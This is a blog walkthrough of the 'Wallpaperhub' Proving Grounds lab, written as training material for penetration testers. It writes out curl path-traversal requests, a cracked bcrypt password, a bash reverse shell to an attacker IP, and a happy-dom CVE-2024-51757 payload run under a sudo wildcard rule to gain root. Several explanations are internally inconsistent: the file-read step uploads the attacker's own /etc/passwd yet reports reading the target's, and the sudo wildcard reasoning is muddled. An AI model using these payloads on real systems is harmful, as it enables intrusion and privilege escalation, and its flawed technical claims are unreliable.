---
layout: post
title: "Offsec Proving Grounds - Wallpaperhub Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-06-21
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, path-traversal, flask, sqlite, sudo, cve-2024-51757]
img: ":2026-06-21-wallpaperhub/Pasted-image-20260621194928.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Wallpaper Hub — Proving Grounds

**IP:** 192.168.104.204
**OS:** Linux
**Stack:** Python Flask / Werkzeug (port 5000), Node.js web-scraper utility
**Vulnerability chain:** Path traversal in multipart upload filename → SQLite DB exfiltration → bcrypt hash cracked → SSH as `wp_hub` → `sudo` wildcard + CVE-2024-51757 (happy-dom script injection) → root

---

## Overview

Wallpaper Hub is a Flask application running on port 5000 that lets users upload wallpaper images. The upload endpoint trusts the `filename` field in the multipart `Content-Disposition` header without sanitizing directory traversal sequences, which makes it a read primitive against arbitrary paths on the filesystem. I used that primitive to pull the app's SQLite database, cracked the bcrypt hash inside it, and SSH'd in as `wp_hub`. From there, a `sudo` rule granting `NOPASSWD` access to a Node.js web-scraper script — combined with a glob wildcard in the allowed path and CVE-2024-51757 in the `happy-dom` library — gave a root shell.

---

## Reconnaissance

### Port Scan

```bash
rustscan -a 192.168.104.204 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version / Notes |
|------|---------|-----------------|
| 22   | SSH     | OpenSSH 9.6p1   |
| 5000 | HTTP    | Werkzeug/3.0.1 Python/3.10.12 |

Port 5000 is the interesting result here. Werkzeug is the WSGI server Flask ships with by default — this is almost certainly a Flask application in development mode, which means the Werkzeug debugger may be enabled and certain debug headers will be present.

### Web Enumeration

Navigating to `http://192.168.104.204:5000/` revealed a wallpaper hosting site called "Wallpaper Hub." I registered an account and browsed the application to map its functionality before touching anything with a scanner.

The main features I identified manually:

- **Upload** — POST to an upload endpoint with a multipart form; accepts image files
- **My Uploads** — lists previously uploaded files by the current user
- **Browse** — public gallery of all wallpapers

I ran a directory scan in parallel:

```bash
ffuf -u http://192.168.104.204:5000/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403
```

This confirmed `/static/wallpapers/` as the upload storage directory. Files land there directly with their original filenames intact — which becomes important shortly.

After logging in and uploading a test image, I noticed the Flask session cookie leaking in the URL redirect:

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621194928.png)

Decoding the session cookie (Flask signs but does not encrypt session cookies by default — the payload is base64-encoded JSON followed by a HMAC signature) revealed:

```json
{"_permanent": true, "username": "admin"}
```

This confirms the application relies solely on the session signature for authentication, not server-side session validation. The session is signed with the app's `SECRET_KEY` — if that key were weak or leaked, cookie forgery would be trivial. For now, I noted this and moved on to the upload functionality.

---

## Vulnerability Identification

### Path Traversal in Multipart Upload Filename

When I uploaded a file through the web UI, I intercepted the request in Burp Suite and examined the multipart body:

```
POST /upload HTTP/1.1
Host: 192.168.104.204:5000
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="wallpaper.jpg"
Content-Type: image/jpeg

<binary data>
------WebKitFormBoundary--
```

The `filename=` field in `Content-Disposition` is the traversal vector. Flask's `request.files` exposes the raw filename string, and if the application uses it — even partially — to construct a save path without sanitization, sequences like `../../` will resolve upward in the directory tree.

I tested by replacing `filename="wallpaper.jpg"` with `filename="../../etc/passwd"` and sending the request. The `/my-uploads` page reflected the path back as the "filename" of my uploaded item:

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621203113.png)

This tells me two things: the server accepted the traversal string in the filename, and the app is echoing the stored filename rather than a sanitized version. The underlying behavior here is a **path traversal write/read confusion** — the application stores files using the user-supplied name as the key but also reads them back using the same key, which means I can use the same technique to *retrieve* files by requesting the traversal path from `/my-uploads` or the static file route.

This vulnerability class is documented under **CWE-22: Improper Limitation of a Pathname to a Restricted Directory ("Path Traversal")**. The root cause is the absence of `werkzeug.utils.secure_filename()` — or equivalent normalization — before the filename is used to construct the storage path.

### SSTI Dead End

My first instinct was to test for **Server-Side Template Injection** via the filename. Flask uses Jinja2, and if the filename were rendered into a template context, a payload like `{% raw %}{{7*7}}{% endraw %}.jpg` would evaluate to `49.jpg`. I tried it — the filename was stored as-is in `/static/wallpapers/{% raw %}{{7*7}}{% endraw %}.jpg` and served back literally. The filename is written to disk and served as a static file, not rendered through Jinja2. Dead end, but worth confirming before moving on.

---

## Exploitation

### Step 1 — Read `/etc/passwd` to Enumerate Users

```bash
curl -s http://192.168.104.204:5000/upload \
  -b "session=<your_session_cookie>" \
  -F "file=@/etc/passwd;filename=../../etc/passwd"
```

The response confirmed upload success. I then fetched the file back via the application's file-serving route:

```bash
curl -s http://192.168.104.204:5000/my-uploads \
  -b "session=<your_session_cookie>"
```

The `/etc/passwd` contents were returned. The interesting user entries:

```
root:x:0:0:root:/root:/bin/bash
wp_hub:x:1000:1000::/home/wp_hub:/bin/bash
```

### Step 2 — Read `.bash_history` to Find the Database Path

With a username in hand, I pivoted to the user's home directory for anything useful. `.bash_history` is a reliable source of operational context — developers running the app locally often reference filenames and paths in their shell history.

```bash
curl -s http://192.168.104.204:5000/upload \
  -b "session=<your_session_cookie>" \
  -F "file=@/dev/null;filename=../../home/wp_hub/.bash_history"
```

The history file contained commands referencing the SQLite database path — specifically `database.db` relative to the application's working directory.

### Step 3 — Exfiltrate the SQLite Database

```bash
curl -s http://192.168.104.204:5000/upload \
  -b "session=<your_session_cookie>" \
  -F "file=@/dev/null;filename=../../home/wp_hub/database.db"
```

I downloaded the database file from the my-uploads route to my attacking machine, then opened it with `sqlitebrowser` to inspect the schema.

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621203825.png)

The `users` table contained:

| id | username | password_hash |
|----|----------|---------------|
| 1  | wp_hub   | `$2b$12$lgsrjRa0imePu9iSnp1UsOPLWqAKKYym/z5R59UijsYZ5ss1nwijS` |

The hash prefix `$2b$12$` identifies this as **bcrypt** with a cost factor of 12. Bcrypt is deliberately slow, so cracking is feasible only against weak passwords.

### Step 4 — Crack the Hash with John

```bash
echo '$2b$12$lgsrjRa0imePu9iSnp1UsOPLWqAKKYym/z5R59UijsYZ5ss1nwijS' > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=bcrypt
```

```
qazwsxedc        (wp_hub)
```

`qazwsxedc` is the keyboard diagonal pattern `q-a-z / w-s-x / e-d-c` — a well-known weak password that appears early in rockyou.

### Step 5 — SSH In and Capture Local Flag

```bash
ssh wp_hub@192.168.104.204
# Password: qazwsxedc
```

```bash
cat ~/local.txt
```

```
b5b0a82fea417811ae3d4c9b8d24cc3a
```

Shell established as `wp_hub`.

---

## Privilege Escalation

### Enumeration

I ran linpeas to get a broad picture of the environment. The users section confirmed `wp_hub` as the only non-root interactive user:

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621204956.png)

`sudo -l` was the more immediately interesting result:

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621205143.png)

```
User wp_hub may run the following commands on wallpaperhub:
    (root) NOPASSWD: /usr/bin/web-scraper /root/web_src_downloaded/*.html
```

Two things jump out here immediately.

**First:** `web-scraper` is not a standard system binary. It is a custom script located at `/usr/bin/web-scraper`. Custom sudo-permitted scripts are always worth reading — they often contain insecure operations or invoke vulnerable libraries.

**Second:** The path contains a shell glob: `*.html`. This matters because of how sudo handles wildcard expansion. The glob is not interpreted by sudo — it is part of the rule string that sudo compares the command against. When the shell expands `*.html` before passing the argument to sudo, `../../tmp/pwn.html` still matches the pattern `*.html` because the glob matches on the filename suffix, not the full path. This is the **sudo wildcard bypass** technique.

### Analyzing the web-scraper Script

```bash
cat /usr/bin/web-scraper
```

The script is a Node.js program. Its core logic loads a local HTML file into `happy-dom` — a headless DOM implementation — and processes `<script>` tags within it. The relevant package version:

```
happy-dom@15.9.0
```

This version is vulnerable to **CVE-2024-51757**. The vulnerability affects how `happy-dom` handles `document.write()` calls containing `<script src="...">` tags. The `src` attribute value is processed as a JavaScript template string and evaluated in the Node.js context, which means a `src` value containing `${require('child_process').execSync('...')}` will be executed by the Node.js runtime — not sandboxed.

The attack surface is simple: craft an HTML file containing a `document.write()` call that injects a `<script src="...">` tag with a Node.js template expression in the `src` attribute.

### Wildcard Path Bypass

The sudo rule is:

```
(root) NOPASSWD: /usr/bin/web-scraper /root/web_src_downloaded/*.html
```

The intended constraint is that the script can only process HTML files under `/root/web_src_downloaded/`. However, the shell expands glob patterns before sudo evaluates the full command string. If I place my payload file at `/tmp/pwn.html`, the argument `../../tmp/pwn.html` will:

1. Match the `*.html` suffix pattern that sudo checks
2. Resolve to `/tmp/pwn.html` when Node.js opens it — because the path is relative to `/root/web_src_downloaded/`, and `../../` walks up to `/`

This is a documented sudo misconfiguration — the sudo man page explicitly warns that wildcards in sudo rules can be bypassed this way (see `sudoers(5)`, section on "command wildcards").

### Build and Execute the Payload

First, I created a reverse shell script:

```bash
cat > /tmp/bash.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/192.168.45.X/4445 0>&1
EOF
chmod +x /tmp/bash.sh
```

Then I crafted the malicious HTML file that triggers CVE-2024-51757. The payload uses `document.write()` to inject a `<script>` tag whose `src` attribute is a Node.js template literal — when happy-dom processes it, the template expression is evaluated in the Node.js runtime context:

```bash
cat > /tmp/pwn.html << 'EOF'
<html>
<body>
<script>
document.write('<script src="${require(\'child_process\').execSync(\'/tmp/bash.sh\')}"></scr' + 'ipt>');
</script>
</body>
</html>
EOF
```

Started a listener on my attacking machine:

```bash
nc -nlvp 4445
```

Then triggered the exploit via the sudo rule with the wildcard bypass:

```bash
sudo /usr/bin/web-scraper /root/web_src_downloaded/../../tmp/pwn.html
```

The path `../../tmp/pwn.html` matches `*.html`, sudo permits it, and Node.js resolves it to `/tmp/pwn.html`. happy-dom processes the HTML, `document.write()` fires, the `src` template literal is evaluated, `execSync` runs `/tmp/bash.sh`, and the reverse shell connects.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
wallpaperhub
root
2202eea9ed33b6bf47190594d829823e
```

![:img](:2026-06-21-wallpaperhub/Pasted-image-20260621211037.png)

---

## What I Learned

**What worked:**

- Going straight to the `filename=` field in the multipart upload after seeing files stored under `/static/wallpapers/` with their original names. The traversal primitive was obvious once I saw the storage behavior.
- Pivoting through `.bash_history` to find the database path. This step is easy to skip, but shell history almost always contains operational context that saves enumeration time.
- Reading the web-scraper source code before trying any generic `sudo` abuse technique. The Node.js + happy-dom combination pointed directly to CVE-2024-51757 rather than requiring a generic exploit.
- Recognizing the sudo wildcard bypass immediately from the `*.html` glob pattern. The rule looks restrictive at a glance but the glob is only a suffix match.

**What I got stuck on:**

- SSTI via the filename field was a reasonable hypothesis — Flask/Jinja2 is the stack, and filename inputs are a classic injection point. But filenames here go to disk as static files, not into a template rendering context. The test took thirty seconds and the negative result was clean, so it wasn't costly.
- `/etc/shadow` was a natural follow-on target after reading `/etc/passwd`, but the Flask worker process runs as a low-privilege user and couldn't read it. This is the correct outcome — the bcrypt hash in the SQLite database was the intended credential source.

**Key takeaway:**

The `filename=` field in multipart `Content-Disposition` is one of the most commonly overlooked injection points in web applications. Werkzeug ships with `secure_filename()` specifically to strip traversal sequences, but it must be called explicitly — Flask does not sanitize the filename automatically. When you see file uploads, always check whether the application uses the raw filename or a sanitized version.

The sudo wildcard bypass is worth internalizing: a `sudo` rule with `*.html` does not restrict to a specific directory. It only requires the argument to end in `.html`. Any path ending in `.html` — including traversals like `../../tmp/payload.html` — will satisfy the rule. The fix is to avoid wildcards in `sudoers` entirely, or to use a wrapper script that validates the full resolved path before executing.

CVE-2024-51757 is a reminder that headless DOM libraries running in Node.js create a substantial attack surface when fed attacker-controlled HTML. `document.write()` with template literal evaluation in the `src` attribute is not an obvious code execution path, but it is a real one — and it runs with whatever privileges the Node.js process holds.

---

## References

- **CWE-22** — Improper Limitation of a Pathname to a Restricted Directory ("Path Traversal"): <https://cwe.mitre.org/data/definitions/22.html>
- **CVE-2024-51757** — happy-dom < 15.10.2 script injection via `document.write()` src template evaluation: <https://nvd.nist.gov/vuln/detail/CVE-2024-51757>
- Werkzeug `secure_filename()` documentation: <https://werkzeug.palletsprojects.com/en/3.0.x/utils/#werkzeug.utils.secure_filename>
- `sudoers(5)` man page — "Command wildcards" section: describes why glob patterns in sudo rules can be bypassed with path traversal
- Flask session cookie structure — base64(JSON payload) + HMAC signature: <https://flask.palletsprojects.com/en/3.0.x/quickstart/#sessions>
- GTFOBins — sudo wildcard abuse: <https://gtfobins.github.io/>
